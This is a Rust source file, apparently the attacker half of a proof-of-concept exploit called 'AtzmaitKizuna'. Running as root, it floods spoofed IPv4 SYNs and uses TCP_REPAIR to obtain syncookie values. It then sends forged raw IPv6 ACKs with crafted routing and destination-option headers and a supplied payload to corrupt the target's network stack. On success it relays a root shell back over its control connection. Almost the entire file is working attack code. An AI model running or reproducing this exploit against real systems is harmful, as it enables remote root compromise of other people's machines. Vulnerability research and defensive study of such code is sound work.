// AtzmaitKizuna PoC — attacker side. Runs as root on the attacker host.
// Reads attacker.conf, floods raw IPv6 ACKs with forged routing/destination
// options, and relays the root shell back to the local terminal.
#![allow(non_camel_case_types)]
use std::io::{self, BufRead, BufReader, Write};
use std::net::{Shutdown, TcpListener};
use std::os::raw::{c_char, c_int, c_void};
use std::thread;
use std::time::Instant;

#[repr(C)] struct SockaddrIn { sin_family: u16, sin_port: u16, sin_addr: u32, sin_zero: [u8; 8] }
#[repr(C)] struct SockaddrIn6 { sin6_family: u16, sin6_port: u16, sin6_flowinfo: u32, sin6_addr: [u8; 16], sin6_scope_id: u32 }

extern "C" {
    fn socket(d: c_int, t: c_int, p: c_int) -> c_int;
    fn bind(fd: c_int, a: *const c_void, l: u32) -> c_int;
    fn connect(fd: c_int, a: *const c_void, l: u32) -> c_int;
    fn setsockopt(fd: c_int, lv: c_int, opt: c_int, v: *const c_void, l: u32) -> c_int;
    fn getsockopt(fd: c_int, lv: c_int, opt: c_int, v: *mut c_void, l: *mut u32) -> c_int;
    fn getsockname(fd: c_int, a: *mut c_void, l: *mut u32) -> c_int;
    fn sendto(fd: c_int, buf: *const c_void, n: usize, fl: c_int, a: *const c_void, l: u32) -> isize;
    fn close(fd: c_int) -> c_int;
    fn inet_pton(af: c_int, s: *const c_char, d: *mut c_void) -> c_int;
    fn usleep(us: u32) -> c_int;
}

const AF_INET: c_int = 2;
const AF_INET6: c_int = 10;
const SOCK_STREAM: c_int = 1;
const SOCK_RAW: c_int = 3;
const IPPROTO_IP: c_int = 0;
const IPPROTO_IPV6: c_int = 41;
const IPPROTO_RAW: c_int = 255;
const IP_HDRINCL: c_int = 10;
const IPV6_HDRINCL: c_int = 36;
const TCP_REPAIR: c_int = 19;
const TCP_REPAIR_QUEUE: c_int = 20;
const TCP_QUEUE_SEQ: c_int = 21;
const TCP_RECV_QUEUE: c_int = 1;
const TCP_SEND_QUEUE: c_int = 2;
const RAW6_POOL: usize = 4;
const MSG_DONTWAIT: c_int = 0x40;

#[derive(Clone)]
struct Cfg {
    local4: String, src4: String, local6: String,
    ctl_port: u16, v: u16, p: u16,
    nsocks: u32, fresh: u32, fill: u32,
    h1: u32, ms1: u64, h2: u32, ms2: u64,
    syn_src: String, syn_n: u16, syn_refresh_ms: u64, syn_refresh_n: u16,
    slide: u64, syn_mode: bool, ack_us: u32,
}

impl Default for Cfg {
    fn default() -> Cfg {
        Cfg { local4: "10.0.2.15".into(), src4: String::new(), local6: "::1".into(), ctl_port: 60000, v: 49100, p: 49101,
              nsocks: 3000, fresh: 64, fill: 42, h1: 100, ms1: 3000, h2: 160, ms2: 20000,
              syn_src: "10.0.2.99".into(), syn_n: 80, syn_refresh_ms: 200, syn_refresh_n: 80, slide: 0, syn_mode: false, ack_us: 0 }
    }
}

fn load_cfg() -> Cfg {
    let mut c = Cfg::default();
    let exe = std::env::current_exe().unwrap_or_default();
    let dir = exe.parent().map(|p| p.to_path_buf()).unwrap_or_default();
    let path = dir.join("attacker.conf");
    if let Ok(text) = std::fs::read_to_string(&path) {
        for line in text.lines() {
            let line = line.split('#').next().unwrap_or("").trim();
            if line.is_empty() { continue; }
            if let Some((k, v)) = line.split_once('=') {
                let k = k.trim(); let v = v.trim();
                match k {
                    "local4" => c.local4 = v.to_string(),
                    "src4" => c.src4 = v.to_string(),
                    "local6" => c.local6 = v.to_string(),
                    "ctl_port" => c.ctl_port = v.parse().unwrap_or(c.ctl_port),
                    "victim_port" => c.v = v.parse().unwrap_or(c.v),
                    "client_port" => c.p = v.parse().unwrap_or(c.p),
                    "nsocks" => c.nsocks = v.parse().unwrap_or(c.nsocks),
                    "fresh" => c.fresh = v.parse().unwrap_or(c.fresh),
                    "fill" => c.fill = v.parse().unwrap_or(c.fill),
                    "stage1_h" => c.h1 = v.parse().unwrap_or(c.h1),
                    "stage1_ms" => c.ms1 = v.parse().unwrap_or(c.ms1),
                    "stage4_h" => c.h2 = v.parse().unwrap_or(c.h2),
                    "stage4_ms" => c.ms2 = v.parse().unwrap_or(c.ms2),
                    "syn_src" => c.syn_src = v.to_string(),
                    "syn_n" => c.syn_n = v.parse().unwrap_or(c.syn_n),
                    "syn_refresh_ms" => c.syn_refresh_ms = v.parse().unwrap_or(c.syn_refresh_ms),
                    "syn_refresh_n" => c.syn_refresh_n = v.parse().unwrap_or(c.syn_refresh_n),
                    "slide" => c.slide = u64::from_str_radix(v.trim_start_matches("0x"), 16).unwrap_or(0),
                    "syn_mode" => c.syn_mode = v == "1" || v == "true",
                    "ack_us" => c.ack_us = v.parse().unwrap_or(c.ack_us),
                    _ => {}
                }
            }
        }
    }
    if c.src4.is_empty() { c.src4 = c.local4.clone(); }
    eprintln!("[cfg] {} local4={} v={} p={} nsocks={} fresh={} fill={} h1={} ms1={} h2={} ms2={} ack_us={} slide=0x{:x}",
        path.display(), c.local4, c.v, c.p, c.nsocks, c.fresh, c.fill, c.h1, c.ms1, c.h2, c.ms2, c.ack_us, c.slide);
    c
}

fn csum(buf: &[u8]) -> u16 {
    let mut s: u32 = 0; let mut i = 0;
    while i + 1 < buf.len() { s += u16::from_be_bytes([buf[i], buf[i+1]]) as u32; i += 2; }
    if i < buf.len() { s += (buf[i] as u32) << 8; }
    while s >> 16 != 0 { s = (s & 0xffff) + (s >> 16); }
    !(s as u16)
}

fn v4(ip: &str) -> [u8;4] {
    let mut a = [0u8;4]; let s = std::ffi::CString::new(ip).unwrap();
    unsafe { inet_pton(AF_INET, s.as_ptr(), a.as_mut_ptr() as *mut c_void); }
    a
}

fn raw_syn4(src: &str, dst: &str, sport: u16, dport: u16) {
    let mut pkt = [0u8; 40];
    pkt[0] = 0x45; pkt[2..4].copy_from_slice(&40u16.to_be_bytes()); pkt[8] = 64; pkt[9] = 6;
    pkt[12..16].copy_from_slice(&v4(src)); pkt[16..20].copy_from_slice(&v4(dst));
    let t = &mut pkt[20..40];
    t[0..2].copy_from_slice(&sport.to_be_bytes()); t[2..4].copy_from_slice(&dport.to_be_bytes());
    t[4..8].copy_from_slice(&0x11111111u32.to_be_bytes()); t[12] = 0x50; t[13] = 0x02; t[14..16].copy_from_slice(&65535u16.to_be_bytes());
    let mut ph = [0u8; 32]; ph[0..8].copy_from_slice(&pkt[12..20]); ph[9] = 6; ph[10..12].copy_from_slice(&20u16.to_be_bytes()); ph[12..32].copy_from_slice(&pkt[20..40]);
    let c = csum(&ph); pkt[36..38].copy_from_slice(&c.to_be_bytes());
    let ipc = csum(&pkt[..20]); pkt[10..12].copy_from_slice(&ipc.to_be_bytes());
    unsafe {
        let fd = socket(AF_INET, SOCK_RAW, IPPROTO_RAW); let one: c_int = 1;
        setsockopt(fd, IPPROTO_IP, IP_HDRINCL, &one as *const _ as *const c_void, 4);
        let mut sa = SockaddrIn { sin_family: AF_INET as u16, sin_port: 0, sin_addr: 0, sin_zero: [0;8] };
        sa.sin_addr = u32::from_ne_bytes(v4(dst));
        sendto(fd, pkt.as_ptr() as *const c_void, 40, 0, &sa as *const _ as *const c_void, 16);
        close(fd);
    }
}

struct Ctx { cfg: Cfg, v: u16, p: u16, seq: u32, ack: u32, cookie: u32, ip6src: [u8;16], dstopts_len: usize, s4mode: bool, s4: [u8;96], raw_fds: Vec<c_int>, raw_idx: usize }

fn raw_ack6(c: &mut Ctx) {
    let hop = 8usize; let ext = (c.dstopts_len + 1) * 8; let plen = hop + ext + 20; let total = 40 + plen;
    let mut pkt = vec![0u8; total];
    pkt[0] = 0x60; pkt[4..6].copy_from_slice(&(plen as u16).to_be_bytes()); pkt[6] = 0; pkt[7] = 64;
    pkt[8..24].copy_from_slice(&c.ip6src);
    let mut d6 = [0u8;16]; let s6 = std::ffi::CString::new(c.cfg.local6.clone()).unwrap(); unsafe { inet_pton(AF_INET6, s6.as_ptr(), d6.as_mut_ptr() as *mut c_void); }
    pkt[24..40].copy_from_slice(&d6);
    let h = 40; pkt[h]=43; pkt[h+1]=0; pkt[h+2]=5; pkt[h+3]=2; pkt[h+4]=0; pkt[h+5]=0; pkt[h+6]=1; pkt[h+7]=0;
    let d = 48; pkt[d]=6; pkt[d+1]=c.dstopts_len as u8; pkt[d+2]=(c.dstopts_len as u8).wrapping_sub(1); pkt[d+3]=0;
    if c.dstopts_len >= 65 {
        for i in 56..48+ext { pkt[i] = 0x41; }
        pkt[128]=0; pkt[129]=4; pkt[116]=0x78; pkt[117]=0; pkt[118]=0; pkt[119]=0;
        pkt[212]=0x78; pkt[213]=0; pkt[214]=0; pkt[215]=0;
        pkt[112]=1; pkt[113]=0; pkt[114]=0; pkt[115]=0;
    }
    if c.s4mode { pkt[112..208].copy_from_slice(&c.s4); }
    let tcp = 40 + hop + ext;
    let t = &mut pkt[tcp..tcp+20];
    t[0..2].copy_from_slice(&c.p.to_be_bytes()); t[2..4].copy_from_slice(&c.v.to_be_bytes());
    t[4..8].copy_from_slice(&c.seq.to_be_bytes()); t[8..12].copy_from_slice(&c.ack.to_be_bytes());
    t[12]=0x50; t[13]= if c.cfg.syn_mode { 0x02 } else { 0x10 }; t[14..16].copy_from_slice(&65535u16.to_be_bytes());
    if c.cfg.syn_mode { t[8..12].copy_from_slice(&0u32.to_be_bytes()); }
    let mut ph = vec![0u8; 60];
    ph[0..32].copy_from_slice(&pkt[8..40]); ph[32..36].copy_from_slice(&20u32.to_be_bytes()); ph[39]=6; ph[40..60].copy_from_slice(&pkt[tcp..tcp+20]);
    let ck = csum(&ph); pkt[tcp+16..tcp+18].copy_from_slice(&ck.to_be_bytes());
    unsafe {
        if c.raw_fds.is_empty() {
            for _ in 0..RAW6_POOL {
                let fd = socket(AF_INET6, SOCK_RAW, IPPROTO_RAW);
                let one: c_int = 1;
                setsockopt(fd, IPPROTO_IPV6, IPV6_HDRINCL, &one as *const _ as *const c_void, 4);
                c.raw_fds.push(fd);
            }
        }
        let fd = c.raw_fds[c.raw_idx % c.raw_fds.len()];
        c.raw_idx = c.raw_idx.wrapping_add(1);
        let sa = SockaddrIn6 { sin6_family: AF_INET6 as u16, sin6_port: 0, sin6_flowinfo: 0, sin6_addr: d6, sin6_scope_id: 0 };
        sendto(fd, pkt.as_ptr() as *const c_void, total, MSG_DONTWAIT, &sa as *const _ as *const c_void, 28);
    }
}

fn do_init(c: &mut Ctx) {
    // Keep the accept queue overflowing while the TCP_REPAIR connection is
    // established. Otherwise the normal connection can complete with a random
    // ISN rather than a syncookie, making every raw ACK fail cookie validation.
    let fc = c.cfg.clone(); let fv = c.v;
    let flood = thread::spawn(move || {
        let t0 = Instant::now();
        while t0.elapsed().as_millis() < 350 {
            for i in 0..fc.syn_n { raw_syn4(&fc.syn_src, &fc.local4, 20000 + i, fv); }
            unsafe { usleep(2000); }
        }
    });
    unsafe { usleep(20000); }
    unsafe {
        let fd = socket(AF_INET, SOCK_STREAM, 0);
        let mut a = SockaddrIn { sin_family: AF_INET as u16, sin_port: c.p.to_be(), sin_addr: 0, sin_zero: [0;8] };
        a.sin_addr = u32::from_ne_bytes(v4(&c.cfg.src4));
        bind(fd, &a as *const _ as *const c_void, 16);
        a.sin_addr = u32::from_ne_bytes(v4(&c.cfg.local4));
        a.sin_port = c.v.to_be();
        connect(fd, &a as *const _ as *const c_void, 16);
        // bind() fails when a previous target re-exec still owns the configured
        // source port. connect() then autobinds an ephemeral port, and the
        // syncookie is bound to that actual port rather than c.p.
        let mut local = SockaddrIn { sin_family: AF_INET as u16, sin_port: 0, sin_addr: 0, sin_zero: [0;8] };
        let mut local_len: u32 = 16;
        if getsockname(fd, &mut local as *mut _ as *mut c_void, &mut local_len) == 0 {
            c.p = u16::from_be(local.sin_port);
        }
        let on: c_int = 1; let mut rq: c_int = TCP_RECV_QUEUE; let mut rcv: u32 = 0; let mut snd: u32 = 0; let mut l: u32 = 4;
        setsockopt(fd, 6, TCP_REPAIR, &on as *const _ as *const c_void, 4);
        setsockopt(fd, 6, TCP_REPAIR_QUEUE, &rq as *const _ as *const c_void, 4);
        getsockopt(fd, 6, TCP_QUEUE_SEQ, &mut rcv as *mut u32 as *mut c_void, &mut l);
        rq = TCP_SEND_QUEUE; setsockopt(fd, 6, TCP_REPAIR_QUEUE, &rq as *const _ as *const c_void, 4);
        getsockopt(fd, 6, TCP_QUEUE_SEQ, &mut snd as *mut u32 as *mut c_void, &mut l);
        c.cookie = rcv.wrapping_sub(1); c.seq = snd; c.ack = rcv;
    }
    flood.join().unwrap();
    let mut q = [0u8;16]; q[0]=0xfd; q[1]=0; q[2]=0; q[3]=1;
    q[4..8].copy_from_slice(&v4(&c.cfg.src4)); q[8..12].copy_from_slice(&v4(&c.cfg.local4));
    // Balance the IPv6 pseudo-header sum against the fake IPv4 pseudo-header.
    // Words 0,1 and 6,7 of the IPv6 source are outside the fake IPv4 tuple,
    // so word 7 can compensate for the IPv6 destination without changing the
    // address/port/sequence used by syncookie validation.
    let mut d6 = [0u8;16]; let s6 = std::ffi::CString::new(c.cfg.local6.clone()).unwrap();
    unsafe { inet_pton(AF_INET6, s6.as_ptr(), d6.as_mut_ptr() as *mut c_void); }
    let mut sum: u32 = 0;
    for i in (0..16).step_by(2) {
        sum += u16::from_be_bytes([q[i], q[i+1]]) as u32;
        sum += u16::from_be_bytes([d6[i], d6[i+1]]) as u32;
    }
    while sum >> 16 != 0 { sum = (sum & 0xffff) + (sum >> 16); }
    let comp = (0xffffu16).wrapping_sub(sum as u16);
    q[14..16].copy_from_slice(&comp.to_be_bytes());
    c.ip6src = q;
}

fn main() {
    let cfg = load_cfg();
    let ls = TcpListener::bind(("0.0.0.0", cfg.ctl_port)).expect("bind");
    eprintln!("[attacker] listening {} (expecting target {})", cfg.ctl_port, cfg.local4);
    let mut started = false;
    loop {
        let (stream, peer) = match ls.accept() {
            Ok(x) => x,
            Err(e) => { eprintln!("[attacker] accept failed: {}", e); continue; }
        };
        if peer.ip().to_string() != cfg.local4 {
            eprintln!("[attacker] reject {} (expected {})", peer.ip(), cfg.local4);
            let _ = stream.shutdown(Shutdown::Both);
            continue;
        }
        let mut w = match stream.try_clone() {
            Ok(w) => w,
            Err(e) => { eprintln!("[attacker] clone failed: {}", e); continue; }
        };
        let mut r = BufReader::new(stream);
        eprintln!("[attacker] connection from {}", peer);
        let mut ctx = Ctx { cfg: cfg.clone(), v: cfg.v, p: cfg.p, seq:0, ack:0, cookie:0, ip6src:[0;16], dstopts_len:100, s4mode:false, s4:[0;96], raw_fds:Vec::new(), raw_idx:0 };
        if !started {
            eprintln!("[attacker] target connected. press Enter to start...");
            let mut dummy = String::new();
            let _ = std::io::stdin().read_line(&mut dummy);
            started = true;
        }
        if writeln!(w, "PARAMS nsocks={} fresh={} fill={} slide=0x{:x} v={} p={} h1={} ms1={} h2={} ms2={}",
                 cfg.nsocks, cfg.fresh, cfg.fill, cfg.slide, cfg.v, cfg.p, cfg.h1, cfg.ms1, cfg.h2, cfg.ms2).is_err()
            || w.flush().is_err() {
            eprintln!("[attacker] failed to send PARAMS");
            continue;
        }
        let mut line = String::new();
        loop {
            line.clear();
            match r.read_line(&mut line) {
                Ok(0) => break,
                Ok(_) => {}
                Err(e) => { eprintln!("[attacker] read error: {}", e); break; }
            }
            let t = line.trim();
            if t.is_empty() { continue; }
            if let Some(msg) = t.strip_prefix("LOG ") {
                println!("[target] {}", msg);
                let _ = std::io::stdout().flush();
                if msg.starts_with("WIN ") {
                    eprintln!("[attacker] WIN seen, relaying shell (Ctrl-D or 'exit' to end)");
                    let mut shell_w = w;
                    thread::spawn(move || {
                        let mut input = io::stdin();
                        let _ = io::copy(&mut input, &mut shell_w);
                        let _ = shell_w.shutdown(Shutdown::Write);
                    });
                    let mut output = io::stdout();
                    let _ = io::copy(&mut r, &mut output);
                    return;
                }
            }
            else if t.starts_with("INIT") {
                let mut it = t.split_whitespace(); it.next();
                if let Some(v) = it.next() { ctx.v = v.parse().unwrap_or(ctx.v); }
                if let Some(p) = it.next() { ctx.p = p.parse().unwrap_or(ctx.p); }
                do_init(&mut ctx);
                if writeln!(w, "OK {} {} {}", ctx.seq, ctx.ack, ctx.cookie).is_err() || w.flush().is_err() {
                    eprintln!("[attacker] failed to send OK");
                    break;
                }
                eprintln!("[attacker] INIT v={} p={} seq={} ack={} cookie={}", ctx.v, ctx.p, ctx.seq, ctx.ack, ctx.cookie);
            } else if t.starts_with("FLOOD") {
                let mut it = t.split_whitespace(); it.next();
                let h: usize = match it.next().and_then(|s| s.parse().ok()) {
                    Some(v) => v,
                    None => { eprintln!("[attacker] bad FLOOD line: {}", t); continue; }
                };
                let ms: u64 = match it.next().and_then(|s| s.parse().ok()) {
                    Some(v) => v,
                    None => { eprintln!("[attacker] bad FLOOD line: {}", t); continue; }
                };
                let hex = it.next().unwrap_or("-");
                ctx.dstopts_len = h;
                if hex != "-" && hex.len() == 192 {
                    for i in 0..96 { ctx.s4[i] = u8::from_str_radix(&hex[2*i..2*i+2], 16).unwrap_or(0); }
                    ctx.s4mode = true;
                } else {
                    if hex != "-" { eprintln!("[attacker] FLOOD payload is {} chars (want 192 hex)", hex.len()); }
                    ctx.s4mode = false;
                }
                let t0 = Instant::now(); let mut last_syn = Instant::now(); let mut sent: u64 = 0;
                while t0.elapsed().as_millis() < ms as u128 {
                    raw_ack6(&mut ctx);
                    sent += 1;
                    if cfg.ack_us != 0 { unsafe { usleep(cfg.ack_us); } }
                    if cfg.syn_refresh_ms > 0 && last_syn.elapsed().as_millis() > cfg.syn_refresh_ms as u128 {
                        for i in 0..cfg.syn_refresh_n { raw_syn4(&cfg.syn_src, &cfg.local4, 20000 + i, ctx.v); }
                        last_syn = Instant::now();
                    }
                }
                if writeln!(w, "DONE").is_err() || w.flush().is_err() {
                    eprintln!("[attacker] failed to send DONE");
                    break;
                }
                eprintln!("[attacker] FLOOD h={} ms={} sent={} done", h, ms, sent);
            } else if t.starts_with("QUIT") {
                break;
            } else {
                eprintln!("[attacker] ignored line: {}", t);
            }
        }
        eprintln!("[attacker] session end, accept again");
    }
}
